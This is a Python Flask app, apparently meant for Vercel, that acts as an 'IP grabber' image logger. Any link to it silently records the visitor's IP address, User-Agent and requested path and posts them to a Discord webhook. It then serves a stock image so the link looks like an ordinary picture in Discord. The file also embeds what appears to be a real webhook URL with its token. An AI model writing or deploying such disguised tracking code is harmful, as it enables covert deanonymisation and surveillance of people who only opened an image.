from flask import Flask, request, send_file
import requests
import io

app = Flask(__name__)

# CONFIGURATION
# Replace with your actual Discord Webhook URL
WEBHOOK_URL = "https://discord.com/api/webhooks/1503005547061055590/0ztzRXvqtwU_Sf5qYySL8XdFOA6RkokUkPc5-UfiRu6AV3Vpkv7iEqmBkaUjn-6QX7yg"
# URL of the actual image you want people to see
IMAGE_URL = "https://n-lightenment.com/wp-content/uploads/2016/08/bliss2.jpg"

@app.route('/', defaults={'path': ''})
@app.route('/<path:path>')
def catch_all(path):
    # 1. Collect Data
    ip_addr = request.headers.get('X-Forwarded-For', request.remote_addr)
    user_agent = request.headers.get('User-Agent')
    
    # 2. Prepare Webhook Payload
    data = {
        "embeds": [{
            "title": "Image Accessed!",
            "color": 16711680, # Red
            "fields": [
                {"name": "IP Address", "value": f"`{ip_addr}`", "inline": True},
                {"name": "User-Agent", "value": f"```{user_agent}
```", "inline": False},
                {"name": "Path Accessed", "value": f"/{path}", "inline": True}
            ]
        }]
    }

    # 3. Send to Discord
    try:
        requests.post(WEBHOOK_URL, json=data)
    except Exception as e:
        print(f"Error sending to webhook: {e}")

    # 4. Fetch and serve the actual image
    # This makes the link appear as an image in Discord
    img_response = requests.get(IMAGE_URL, stream=True)
    return send_file(
        io.BytesIO(img_response.content),
        mimetype='image/png'
    )

# Required for Vercel
def handler(request):
    return app(request)
